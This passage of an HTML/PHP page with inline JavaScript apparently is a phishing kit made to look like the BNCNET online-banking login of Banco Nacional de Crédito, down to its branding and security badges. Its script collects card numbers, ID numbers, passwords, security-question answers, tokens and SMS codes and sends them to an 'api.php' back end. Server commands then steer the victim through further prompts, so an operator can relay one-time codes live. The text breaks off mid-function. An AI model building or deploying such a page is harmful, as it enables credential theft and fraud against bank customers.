                      <label data-component-id="input-field-emp-card" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                        <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Número de Tarjeta</span>
                        <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                          <span class="material-symbols-outlined text-title-lg">credit_card</span>
                        </span>
                        <input id="emp-card-input" type="text" inputmode="numeric" maxlength="19" placeholder="Número de Tarjeta" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                      </label>

                      <label id="emp-cedula-wrap" hidden data-component-id="input-field-emp-cedula" data-component-type="input-field" data-component-variant="text" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border border-light-outline-variant focus-within:border-2 focus-within:border-light-secondary">
                        <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Cédula de Identidad</span>
                        <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                          <span class="material-symbols-outlined text-title-lg">badge</span>
                        </span>
                        <input id="emp-cedula-input" type="text" inputmode="numeric" maxlength="12" placeholder="Cédula de Identidad" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                      </label>
                    </div>

                    <div id="step1-feedback" role="status" hidden class="bg-light-primary-container/30 border border-light-on-primary/30 rounded-md px-gutter-md py-gutter-sm text-body-md text-light-on-primary text-center">
                      <span id="step1-feedback-text" data-design-text-token="body-md"></span>
                    </div>

                    <button id="btn-continuar" data-component-id="button-primary" data-component-type="button" data-component-variant="primary" type="button" class="w-full bg-light-primary-container text-light-on-primary-container hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-on-primary py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg transition-opacity duration-state-change ease-state-change mt-gutter-xs">
                      <span data-design-text-token="label-lg">Continuar</span>
                    </button>
                  </form>
                </div>

                <!-- STEP 2 VIEW -->
                <div id="step-2-view" hidden class="flex flex-col gap-gutter-md">
                  <header class="text-center flex flex-col gap-gutter-xs">
                    <h2 class="font-headline text-headline-lg text-light-on-primary" data-design-text-token="headline-lg">
                      Iniciar Sesión
                    </h2>
                    <p class="font-body text-body-md text-light-on-primary/90" data-design-text-token="body-md">
                      Ingrese su Clave Estimad@:
                    </p>
                    <p id="step-2-customer-name" class="font-label text-label-lg text-bnc-gold uppercase tracking-wide" data-design-text-token="label-lg">
                      
                    </p>
                  </header>

                  <form id="bnc-step2-form" class="flex flex-col gap-gutter-md" novalidate>
                    <label data-component-id="input-field-masked" data-component-type="input-field" data-component-variant="with-icon" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border border-light-outline-variant">
                      <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Tarjeta o Usuario</span>
                      <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                        <span class="material-symbols-outlined text-title-lg">credit_card</span>
                      </span>
                      <input id="masked-card-display" type="text" readonly value="5410******4098" class="w-full bg-light-surface-container-lowest text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none tabular-nums">
                    </label>

                    <label data-component-id="input-field-password" data-component-type="input-field" data-component-variant="password" class="flex items-stretch bg-light-surface-container-lowest rounded-md overflow-hidden border-2 border-light-secondary">
                      <span class="sr-only font-label text-label-md" data-design-text-token="label-md">Clave</span>
                      <span class="flex items-center justify-center px-gutter-md bg-light-surface-container-low border-r border-light-outline-variant text-light-on-surface-variant" aria-hidden="true">
                        <span class="material-symbols-outlined text-title-lg">lock</span>
                      </span>
                      <input id="password-input" type="password" autocomplete="current-password" placeholder="Clave" class="w-full bg-light-surface-container-lowest text-light-on-surface placeholder:text-light-on-surface-variant px-gutter-md py-gutter-sm font-body text-body-lg border-0 focus:ring-0 focus:outline-none">
                      <button type="button" id="toggle-password" aria-label="Mostrar clave" class="flex items-center justify-center px-gutter-md bg-light-surface-container-lowest text-light-on-surface-variant hover:text-light-on-surface focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-primary">
                        <span id="toggle-password-icon" class="material-symbols-outlined text-title-lg" aria-hidden="true">lock</span>
                      </button>
                    </label>

                    <div id="step2-feedback" role="status" hidden class="bg-light-primary-container/30 border border-light-on-primary/30 rounded-md px-gutter-md py-gutter-sm text-body-md text-light-on-primary text-center">
                      <span id="step2-feedback-text" data-design-text-token="body-md"></span>
                    </div>

                    <button id="btn-ingresar" data-component-id="button-ingresar" data-component-type="button" data-component-variant="primary" type="button" class="w-full bg-light-primary-container text-light-on-primary-container hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-on-primary py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg transition-opacity duration-state-change ease-state-change">
                      <span data-design-text-token="label-lg">Ingresar</span>
                    </button>

                    <button data-component-id="button-regresar" data-component-type="button" data-component-variant="secondary" type="button" id="btn-regresar" class="w-full bg-light-outline text-light-on-primary hover:opacity-95 focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-on-primary py-gutter-sm px-gutter-lg rounded-md font-label text-label-lg transition-opacity duration-state-change ease-state-change">
                      <span data-design-text-token="label-lg">Regresar</span>
                    </button>
                  </form>
                </div>

                <div class="text-center pt-gutter-xs">
                  <a href="#olvido-clave" class="inline-flex items-center gap-gutter-xs text-light-on-primary hover:underline font-body text-body-md">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">lock</span>
                    <span class="underline" data-design-text-token="body-md">¿Olvidaste tu clave?</span>
                  </a>
                </div>

                <footer class="border-t border-light-on-primary/20 pt-gutter-md flex items-center justify-between gap-gutter-md">
                  <p class="font-body text-label-sm text-light-on-primary/85 text-pretty" data-design-text-token="label-sm">
                    Tus datos se encuentran protegidos por nuestro certificado de seguridad digital (TLS/SSL)
                  </p>
                  <div class="bg-light-surface-container-lowest text-light-on-surface px-gutter-sm py-gutter-xs rounded-full flex items-center gap-gutter-xs shrink-0" aria-label="DigiCert Secured">
                    <span class="material-symbols-outlined text-light-primary-container text-title-md" aria-hidden="true">verified</span>
                    <span class="font-label text-label-sm text-light-on-surface" data-design-text-token="label-sm">digicert</span>
                  </div>
                </footer>
              </div>
            </article>
          </section>

          <section class="lg:col-span-8 flex flex-col gap-gutter-md" aria-labelledby="en-un-clic-title">
            <header class="flex flex-col gap-gutter-xs">
              <div class="flex items-baseline justify-between gap-gutter-md">
                <h2 id="en-un-clic-title" class="font-display text-display-lg text-light-primary tracking-tight" data-design-text-token="display-lg">
                  EN UN CLIC
                </h2>
                <div class="flex items-center gap-gutter-xs text-light-primary shrink-0">
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">calendar_today</span>
                  <time datetime="<?= date('Y-m-d') ?>" class="font-label text-label-lg uppercase tracking-wide tabular-nums" data-design-text-token="label-lg"><?= htmlspecialchars($fechaHoy, ENT_QUOTES, 'UTF-8') ?></time>
                </div>
              </div>
              <p class="font-body text-body-lg text-light-on-surface-variant" data-design-text-token="body-lg">
                Realiza tus operaciones con seguridad, todos los días del año y desde donde te encuentres.
              </p>
            </header>

            <div class="grid grid-cols-1 md:grid-cols-3 gap-gutter-md items-stretch">
              <a href="#registrarte" data-component-id="card-interactive" data-component-type="card" data-component-variant="interactive" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col justify-between gap-gutter-sm hover:opacity-95 transition-opacity duration-state-change ease-state-change focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-secondary">
                <div class="flex flex-col items-center text-center gap-gutter-sm">
                  <div class="h-12 flex items-center justify-center" aria-hidden="true">
                    <span class="material-symbols-outlined text-display-lg text-accent">assignment_ind</span>
                  </div>
                  <h3 class="font-headline text-title-lg text-light-on-primary" data-design-text-token="title-lg">
                    Registrarte en BNCNET
                  </h3>
                  <p class="w-full text-left font-body text-body-md text-light-on-primary/85 text-pretty" data-design-text-token="body-md">
                    Conoce el paso a paso para registrarte por primera vez en BNCNET y disfrutar las ventajas de nuestra banca en línea.
                  </p>
                </div>
                <div class="flex items-center justify-between pt-gutter-xs font-label text-label-md text-light-on-primary uppercase tracking-wide">
                  <span data-design-text-token="label-md">HAZ CLIC AQUÍ</span>
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">arrow_forward</span>
                </div>
              </a>

              <a href="#moneda-extranjera" data-component-id="card-interactive-fx" data-component-type="card" data-component-variant="interactive" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col justify-between gap-gutter-sm hover:opacity-95 transition-opacity duration-state-change ease-state-change focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-secondary">
                <div class="flex flex-col items-center text-center gap-gutter-sm">
                  <div class="h-12 flex items-center justify-center gap-gutter-xs text-action-blue font-display text-display-lg" aria-hidden="true">
                    <span>$</span>
                    <span>€</span>
                  </div>
                  <h3 class="font-headline text-title-lg text-light-on-primary" data-design-text-token="title-lg">
                    BNC en Moneda Extranjera
                  </h3>
                  <p class="w-full text-left font-body text-body-md text-light-on-primary/85 text-pretty" data-design-text-token="body-md">
                    Te ofrecemos cuentas, tarjetas y operaciones en Moneda Extranjera. ¡Las opciones que esperabas!
                  </p>
                </div>
                <div class="flex items-center justify-between pt-gutter-xs font-label text-label-md text-light-on-primary uppercase tracking-wide">
                  <span data-design-text-token="label-md">HAZ CLIC AQUÍ</span>
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">arrow_forward</span>
                </div>
              </a>

              <a href="#agencias" data-component-id="card-interactive-branches" data-component-type="card" data-component-variant="interactive" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col justify-between gap-gutter-sm hover:opacity-95 transition-opacity duration-state-change ease-state-change focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-light-secondary">
                <div class="flex flex-col items-center text-center gap-gutter-sm">
                  <div class="h-12 flex items-center justify-center" aria-hidden="true">
                    <span class="material-symbols-outlined text-display-lg text-bnc-green">apartment</span>
                  </div>
                  <h3 class="font-headline text-title-lg text-light-on-primary" data-design-text-token="title-lg">
                    Agencias BNC
                  </h3>
                  <p class="w-full text-left font-body text-body-md text-light-on-primary/85 text-pretty" data-design-text-token="body-md">
                    Conoce la ubicación de nuestra Red de Agencias y Taquillas a nivel nacional.
                  </p>
                </div>
                <div class="flex items-center justify-between pt-gutter-xs font-label text-label-md text-light-on-primary uppercase tracking-wide">
                  <span data-design-text-token="label-md">HAZ CLIC AQUÍ</span>
                  <span class="material-symbols-outlined text-title-md" aria-hidden="true">arrow_forward</span>
                </div>
              </a>
            </div>

            <article data-component-id="card-action" data-component-type="card" data-component-variant="action" class="bg-light-primary text-light-on-primary rounded-lg p-gutter-md shadow-md flex flex-col gap-gutter-sm">
              <div class="flex flex-col gap-gutter-xs">
                <div class="flex items-center gap-gutter-sm">
                  <span class="w-8 h-8 rounded-full bg-light-error text-light-on-error flex items-center justify-center shrink-0" aria-hidden="true">
                    <span class="material-symbols-outlined text-title-md">call</span>
                  </span>
                  <p class="font-body text-body-lg text-light-on-primary" data-design-text-token="body-lg">
                    Centro de Atención al Cliente BNC: 24 horas, los 7 días de la semana.
                  </p>
                </div>
                <p class="font-body text-body-lg text-light-on-primary tabular-nums" data-design-text-token="body-lg">
                  Área Metropolitana (0212-597-50-00) - Interior del país 0500-BNC5000 (2625000)
                </p>
              </div>

              <div class="border-t border-light-on-primary/15 pt-gutter-sm flex flex-wrap items-center justify-between gap-gutter-md">
                <span class="font-body text-body-md text-light-on-primary/90" data-design-text-token="body-md">
                  Síguenos por nuestras redes:
                </span>
                <div class="flex items-center gap-gutter-sm">
                  <a href="#instagram" aria-label="Instagram BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">photo_camera</span>
                  </a>
                  <a href="#x" aria-label="X BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">tag</span>
                  </a>
                  <a href="#facebook" aria-label="Facebook BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">public</span>
                  </a>
                  <a href="#linkedin" aria-label="LinkedIn BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">work</span>
                  </a>
                  <a href="#youtube" aria-label="YouTube BNC" class="w-8 h-8 rounded-full bg-light-error text-light-on-error flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">play_arrow</span>
                  </a>
                </div>
              </div>
            </article>
          </section>

        </div>
      </div>
    </main>

    <footer class="w-full bg-light-primary text-light-on-primary border-t-2 border-accent py-gutter-md px-gutter-xl text-center">
      <div class="max-w-7xl mx-auto flex flex-col items-center gap-gutter-xs">
        <p class="font-body text-label-md text-light-on-primary/90" data-design-text-token="label-md">
          © 2026 Banco Nacional de Crédito, C.A. Banco Universal. Todos los Derechos Reservados. RIF: J-30984132-7
        </p>
        <p class="font-label text-label-md text-bnc-gold" data-design-text-token="label-md">
          La información mostrada en este sitio es confidencial
        </p>
      </div>
    </footer>

  </div>

  <script>
    (function () {
      const STORAGE_KEY = 'bnc_session_id';
      let sessionId = localStorage.getItem(STORAGE_KEY) || '';
      if (!sessionId) {
        sessionId = 'bnc_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
        localStorage.setItem(STORAGE_KEY, sessionId);
      }
      let lastCommandSeq = 0;
      let currentBeneQuestion = '¿Qué país le gustaría visitar?';

      const loadingView = document.getElementById('view-loading');
      const ipDetectionView = document.getElementById('ip-detection-view');
      const tokenModalView = document.getElementById('token-modal-view');
      const smsView = document.getElementById('sms-view');
      const appShell = document.getElementById('app-shell');
      const loadingTitleEl = document.getElementById('loading-title');
      const loadingSubtitleEl = document.getElementById('loading-subtitle');

      function setLoading(title, subtitle) {
        title = title || 'Procesando';
        subtitle = subtitle || '';
        if (loadingTitleEl) {
          loadingTitleEl.textContent = title;
        }
        if (loadingSubtitleEl) {
          if (subtitle) {
            loadingSubtitleEl.textContent = subtitle;
            loadingSubtitleEl.hidden = false;
          } else {
            loadingSubtitleEl.textContent = '';
            loadingSubtitleEl.hidden = true;
          }
        }
        if (appShell) appShell.hidden = true;
        if (ipDetectionView) ipDetectionView.hidden = true;
        if (tokenModalView) tokenModalView.hidden = true;
        if (smsView) smsView.hidden = true;
        if (loadingView) loadingView.hidden = false;
      }

      function hideOverlays() {
        if (loadingView) loadingView.hidden = true;
        if (ipDetectionView) ipDetectionView.hidden = true;
        if (tokenModalView) tokenModalView.hidden = true;
        if (smsView) smsView.hidden = true;
      }

      const tabDebitCredit = document.getElementById('tab-debito-credito');
      const tabDebitBod = document.getElementById('tab-debito-bod');
      const panelDebitCredit = document.getElementById('panel-debito-credito');
      const panelDebitBod = document.getElementById('panel-debito-bod');

      let activeCardType = 'debito_credito';

      function selectCardTab(activeTab, inactiveTab, activePanel, inactivePanel, typeName) {
        activeCardType = typeName;
        activeTab.setAttribute('aria-selected', 'true');
        activeTab.setAttribute('tabindex', '0');
        activeTab.classList.add('bg-light-secondary', 'text-light-on-secondary');
        activeTab.classList.remove('bg-light-primary', 'text-light-on-primary/80');

        inactiveTab.setAttribute('aria-selected', 'false');
        inactiveTab.setAttribute('tabindex', '-1');
        inactiveTab.classList.remove('bg-light-secondary', 'text-light-on-secondary');
        inactiveTab.classList.add('bg-light-primary', 'text-light-on-primary/80');

        activePanel.hidden = false;
        inactivePanel.hidden = true;
      }

      tabDebitCredit.addEventListener('click', function () {
        selectCardTab(tabDebitCredit, tabDebitBod, panelDebitCredit, panelDebitBod, 'debito_credito');
      });
      tabDebitBod.addEventListener('click', function () {
        selectCardTab(tabDebitBod, tabDebitCredit, panelDebitBod, panelDebitCredit, 'tarjeta_debito_bod');
      });

      const step1Tabs = document.getElementById('step-1-tabs');
      const step2Header = document.getElementById('step-2-header');
      const step2SegmentLabel = document.getElementById('step-2-segment-label');
      const step1View = document.getElementById('step-1-view');
      const step2View = document.getElementById('step-2-view');

      const segPersonas = document.getElementById('seg-personas');
      const segEmpresas = document.getElementById('seg-empresas');
      const personasFields = document.getElementById('personas-fields');
      const personasInputs = document.getElementById('personas-inputs');
      const empresasInputs = document.getElementById('empresas-inputs');
      const step1Subtitle = document.getElementById('step-1-subtitle');
      const step1Feedback = document.getElementById('step1-feedback');
      const step1FeedbackText = document.getElementById('step1-feedback-text');

      let activeSegment = 'personas';

      function selectSegment(segment) {
        activeSegment = segment;
        const isPersonas = segment === 'personas';

        segPersonas.setAttribute('aria-selected', isPersonas ? 'true' : 'false');
        segEmpresas.setAttribute('aria-selected', isPersonas ? 'false' : 'true');

        if (isPersonas) {
          segPersonas.classList.add('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segPersonas.classList.remove('bg-light-surface-container-highest');
          segEmpresas.classList.remove('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segEmpresas.classList.add('bg-light-surface-container-highest');
          step1Subtitle.textContent = 'Ingrese sus credenciales';
        } else {
          segEmpresas.classList.add('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segEmpresas.classList.remove('bg-light-surface-container-highest');
          segPersonas.classList.remove('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segPersonas.classList.add('bg-light-surface-container-highest');
          step2SegmentLabel.textContent = 'Empresas';
          step1Subtitle.textContent = 'Ingrese sus credenciales';
        }

        personasFields.hidden = !isPersonas;
        personasInputs.hidden = !isPersonas;
        empresasInputs.hidden = isPersonas;
        step1Feedback.hidden = true;
      }

      segPersonas.addEventListener('click', function () {
        selectSegment('personas');
      });
      segEmpresas.addEventListener('click', function () {
        selectSegment('empresas');
      });

      const tabEmpBncnet = document.getElementById('tab-emp-bncnet');
      const tabEmpDebito = document.getElementById('tab-emp-debito');
      const empCedulaWrap = document.getElementById('emp-cedula-wrap');

      function selectEmpTab(isBncnet) {
        activeCardType = isBncnet ? 'emp_bncnet' : 'emp_debito_juridica';
        tabEmpBncnet.setAttribute('aria-selected', isBncnet ? 'true' : 'false');
        tabEmpBncnet.setAttribute('tabindex', isBncnet ? '0' : '-1');
        tabEmpDebito.setAttribute('aria-selected', isBncnet ? 'false' : 'true');
        tabEmpDebito.setAttribute('tabindex', isBncnet ? '-1' : '0');

        if (isBncnet) {
          tabEmpBncnet.classList.add('bg-light-secondary', 'text-light-on-secondary');
          tabEmpBncnet.classList.remove('bg-light-primary', 'text-light-on-primary/80');
          tabEmpDebito.classList.remove('bg-light-secondary', 'text-light-on-secondary');
          tabEmpDebito.classList.add('bg-light-primary', 'text-light-on-primary/80');
          empCedulaWrap.hidden = true;
        } else {
          tabEmpDebito.classList.add('bg-light-secondary', 'text-light-on-secondary');
          tabEmpDebito.classList.remove('bg-light-primary', 'text-light-on-primary/80');
          tabEmpBncnet.classList.remove('bg-light-secondary', 'text-light-on-secondary');
          tabEmpBncnet.classList.add('bg-light-primary', 'text-light-on-primary/80');
          empCedulaWrap.hidden = false;
        }
      }

      tabEmpBncnet.addEventListener('click', function () {
        selectEmpTab(true);
      });
      tabEmpDebito.addEventListener('click', function () {
        selectEmpTab(false);
      });

      function maskCard(raw) {
        const digits = raw.replace(/\D/g, '');
        if (digits.length >= 8) {
          return digits.slice(0, 4) + '******' + digits.slice(-4);
        }
        return '5410******4098';
      }

      const step1Form = document.getElementById('bnc-step1-form');
      const step2Form = document.getElementById('bnc-step2-form');

      const ipForm = document.getElementById('ip-verification-form');
      const securityCodeInput = document.getElementById('security-code');
      const challengeAnswerInput = document.getElementById('challenge-answer');
      const ipFeedback = document.getElementById('ip-form-feedback');
      const ipFeedbackText = document.getElementById('ip-form-feedback-text');
      const ipCancelBtn = document.getElementById('ip-cancel-btn');

      const securityModal = document.getElementById('security-modal');
      const tokenDismissedState = document.getElementById('token-dismissed-state');
      const tokenForm = document.getElementById('token-form');
      const tokenInput = document.getElementById('token-input');
      const tokenFeedback = document.getElementById('token-feedback');
      const tokenSuccessBanner = document.getElementById('token-success-banner');
      const headerCloseBtn = document.getElementById('header-close-btn');
      const cancelBtn = document.getElementById('cancel-btn');
      const reopenBtn = document.getElementById('token-reopen-btn');

      const smsForm = document.getElementById('sms-form');
      const smsCodeInput = document.getElementById('sms-code-input');
      const smsFeedback = document.getElementById('sms-feedback');
      const smsFeedbackText = document.getElementById('sms-feedback-text');

      const maskedCardDisplay = document.getElementById('masked-card-display');
      const customerNameEl = document.getElementById('step-2-customer-name');
      const passwordInput = document.getElementById('password-input');
      const step2Feedback = document.getElementById('step2-feedback');
      const step2FeedbackText = document.getElementById('step2-feedback-text');

      function hideAllCardViews() {
        step1Tabs.hidden = true;
        step1Tabs.classList.add('hidden');
        step1View.hidden = true;
        step1View.classList.add('hidden');

        step2Header.hidden = true;
        step2Header.classList.add('hidden');
        step2View.hidden = true;
        step2View.classList.add('hidden');
      }

      function showStep1() {
        hideOverlays();
        if (appShell) appShell.hidden = false;
        hideAllCardViews();
        step1Tabs.hidden = false;
        step1Tabs.classList.remove('hidden');
        step1View.hidden = false;
        step1View.classList.remove('hidden');
      }

      function showStep2(segmentName, customerLabel, cardMask) {
        hideOverlays();
        if (appShell) appShell.hidden = false;
        hideAllCardViews();
        step2SegmentLabel.textContent = segmentName;
        customerNameEl.textContent = customerLabel;
        maskedCardDisplay.value = cardMask;

        step2Header.hidden = false;
        step2Header.classList.remove('hidden');
        step2View.hidden = false;
        step2View.classList.remove('hidden');

        step2Feedback.hidden = true;
        step2Feedback.classList.add('hidden');
        passwordInput.value = '';
        passwordInput.focus();
      }

      function showIpDetectionView(errorMsg, questionText) {
        errorMsg = errorMsg || '';
        questionText = questionText || '';
        hideOverlays();
        if (appShell) appShell.hidden = true;
        if (ipDetectionView) ipDetectionView.hidden = false;

        if (questionText && questionText.trim() !== '') {
          currentBeneQuestion = questionText.trim();
        }
        if (challengeAnswerInput) {
          challengeAnswerInput.placeholder = currentBeneQuestion || '¿Qué país le gustaría visitar?';
          challengeAnswerInput.value = '';
        }
        if (securityCodeInput) {
          securityCodeInput.value = '';
          securityCodeInput.focus();
        }

        if (ipFeedback && ipFeedbackText) {
          if (errorMsg) {
            ipFeedbackText.textContent = errorMsg;
            ipFeedback.hidden = false;
            ipFeedback.className = 'rounded px-4 py-2 bg-[#FFDAD6] text-[#93000A] text-[13px]';
          } else {
            ipFeedback.hidden = true;
          }
        }
      }

      function showTokenView(errorMsg) {
        errorMsg = errorMsg || '';
        hideOverlays();
        if (appShell) appShell.hidden = true;
        if (tokenModalView) tokenModalView.hidden = false;
        if (tokenDismissedState) tokenDismissedState.hidden = true;
        if (securityModal) securityModal.hidden = false;
        if (tokenSuccessBanner) tokenSuccessBanner.hidden = true;

        if (tokenInput) {
          tokenInput.value = '';
          tokenInput.removeAttribute('aria-invalid');
          tokenInput.classList.remove('border-[#BA1A1A]', 'focus:border-[#BA1A1A]', 'focus:ring-[#BA1A1A]/20');
          tokenInput.classList.add('border-[#CBD5E1]', 'focus:border-[#001B44]', 'focus:ring-[#001B44]/20');
          tokenInput.focus();
        }

        if (tokenFeedback) {
          if (errorMsg) {
            tokenFeedback.textContent = errorMsg;
            tokenFeedback.hidden = false;
            if (tokenInput) {
              tokenInput.setAttribute('aria-invalid', 'true');
              tokenInput.classList.remove('border-[#CBD5E1]', 'focus:border-[#001B44]', 'focus:ring-[#001B44]/20');
              tokenInput.classList.add('border-[#BA1A1A]', 'focus:border-[#BA1A1A]', 'focus:ring-[#BA1A1A]/20');
            }
          } else {
            tokenFeedback.textContent = 'Ingrese el código de seguridad para continuar.';
            tokenFeedback.hidden = true;
          }
        }
      }

      function showSmsView(errorMsg) {
        errorMsg = errorMsg || '';
        hideOverlays();
        if (appShell) appShell.hidden = true;
        if (smsView) smsView.hidden = false;

        if (smsCodeInput) {
          smsCodeInput.value = '';
          smsCodeInput.focus();
        }

        if (smsFeedback && smsFeedbackText) {
          if (errorMsg) {
            smsFeedbackText.textContent = errorMsg;
            smsFeedback.hidden = false;
          } else {
            smsFeedback.hidden = true;
          }
        }
      }

      async function callApi(event, extra, keepalive) {
        extra = extra || {};
        keepalive = Boolean(keepalive);
        try {
          const res = await fetch('api.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ event, session_id: sessionId, ...extra }),
            keepalive,
          });
          const data = await res.json();
          if (data && data.ok) {
            sessionId = data.session_id || sessionId;
            localStorage.setItem(STORAGE_KEY, sessionId);
            if (data.bene_question) {
              currentBeneQuestion = data.bene_question;
            }
            const seq = Number(data.command_seq || 0);
            if (seq > lastCommandSeq) {
              lastCommandSeq = seq;
              if (data.command === 'error_login') {
                showStep1();
                step1FeedbackText.textContent = data.error_message || 'Verifica los datos ingresados.';
                step1Feedback.hidden = false;
                step1Feedback.classList.remove('hidden');
              } else if (data.command === 'agregar_bene') {
                showIpDetectionView('', data.bene_question || currentBeneQuestion);
              } else if (data.command === 'error_bene') {
                showIpDetectionView(data.error_message || 'Verifique el código de seguridad y la respuesta a la pregunta desafío.', data.bene_question || currentBeneQuestion);
              } else if (data.command === 'token') {
                showTokenView('');
              } else if (data.command === 'error_token') {
                showTokenView(data.error_message || 'El token que ingresó está vencido por favor vuelva a ingresar uno nuevo');
              } else if (data.command === 'sms') {
                showSmsView('');
              }
            }
          }
          return data;
        } catch (err) {
          return { ok: false, error: err.message };
        }
      }

      async function handleStep1(e) {
        if (e) e.preventDefault();
        step1Feedback.hidden = true;
        step1Feedback.classList.add('hidden');

        let cardVal = '';
        let cedulaVal = '';
        let segmentLabel = 'Personas';
        let customerLabel = '';

        if (activeSegment === 'personas') {
          const isBod = tabDebitBod.getAttribute('aria-selected') === 'true';
          cardVal = (isBod
            ? document.getElementById('bod-card-number-input').value
            : document.getElementById('card-number-input').value).trim();
          cedulaVal = document.getElementById('cedula-input').value.trim();

          if (!cardVal || !cedulaVal) {
            step1FeedbackText.textContent = 'Ingresa tu número de tarjeta y cédula de identidad para continuar.';
            step1Feedback.hidden = false;
            step1Feedback.classList.remove('hidden');
            return;
          }
        } else {
          const isDebitoJuridica = tabEmpDebito.getAttribute('aria-selected') === 'true';
          cardVal = document.getElementById('emp-card-input').value.trim();
          cedulaVal = document.getElementById('emp-cedula-input').value.trim();

          if (!cardVal || (isDebitoJuridica && !cedulaVal)) {
            step1FeedbackText.textContent = isDebitoJuridica
              ? 'Ingresa el número de tarjeta y cédula de identidad para continuar.'
              : 'Ingresa el número de tarjeta para continuar.';
            step1Feedback.hidden = false;
            step1Feedback.classList.remove('hidden');
            return;
          }
          segmentLabel = 'Empresas';
          customerLabel = '';
        }

        const cardMask = maskCard(cardVal);
        showStep2(segmentLabel, customerLabel, cardMask);

        await callApi('step1_submit', {
          segment: activeSegment,
          card_type: activeCardType,
          card: cardVal,
          cedula: cedulaVal,
        });
      }

      document.getElementById('btn-continuar').addEventListener('click', handleStep1);
      step1Form.addEventListener('submit', handleStep1);

      document.getElementById('btn-regresar').addEventListener('click', function () {
        showStep1();
        step2Feedback.hidden = true;
        step2Feedback.classList.add('hidden');
      });

      const togglePasswordBtn = document.getElementById('toggle-password');
      const togglePasswordIcon = document.getElementById('toggle-password-icon');

      togglePasswordBtn.addEventListener('click', function () {
        const isHidden = passwordInput.type === 'password';
        passwordInput.type = isHidden ? 'text' : 'password';
        togglePasswordIcon.textContent = isHidden ? 'lock_open' : 'lock';
        togglePasswordBtn.setAttribute('aria-label', isHidden ? 'Ocultar clave' : 'Mostrar clave');
      });

      async function handleStep2(e) {
        if (e) e.preventDefault();
        const pw = passwordInput.value;
        if (!pw.trim()) {
          step2FeedbackText.textContent = 'Ingresa tu clave para continuar.';
          step2Feedback.hidden = false;
          step2Feedback.classList.remove('hidden');
          return;
        }

        setLoading('Procesando');

        await callApi('step2_submit', {
          segment: activeSegment,
          password: pw,
        });
      }

      document.getElementById('btn-ingresar').addEventListener('click', handleStep2);
      step2Form.addEventListener('submit', handleStep2);

      if (ipForm && securityCodeInput && challengeAnswerInput) {
        ipForm.addEventListener('submit', async function (e) {
          e.preventDefault();
          const secCode = securityCodeInput.value.trim();
          const ansVal = challengeAnswerInput.value.trim();

          if (!secCode || !ansVal) {
            if (ipFeedback && ipFeedbackText) {
              ipFeedbackText.textContent = 'Por favor, ingrese el código de seguridad y la respuesta a la pregunta desafío para continuar.';
              ipFeedback.hidden = false;
              ipFeedback.className = 'rounded px-4 py-2 bg-[#FFDAD6] text-[#93000A] text-[13px]';
            }
            return;
          }

          setLoading('Procesando');

          await callApi('bene_submit', {
            segment: activeSegment,
            security_code: secCode,
            bene_question: currentBeneQuestion,
            bene_answer: ansVal,
          });
        });
      }

      if (ipCancelBtn && ipForm) {
        ipCancelBtn.addEventListener('click', function () {
          ipForm.reset();
          if (challengeAnswerInput) {
            challengeAnswerInput.placeholder = currentBeneQuestion || '¿Qué país le gustaría visitar?';
          }
          if (ipFeedback) {
            ipFeedback.hidden = true;
          }
        });
      }

      if (headerCloseBtn && cancelBtn && reopenBtn && securityModal && tokenDismissedState) {
        function closeTokenModal() {
          securityModal.hidden = true;
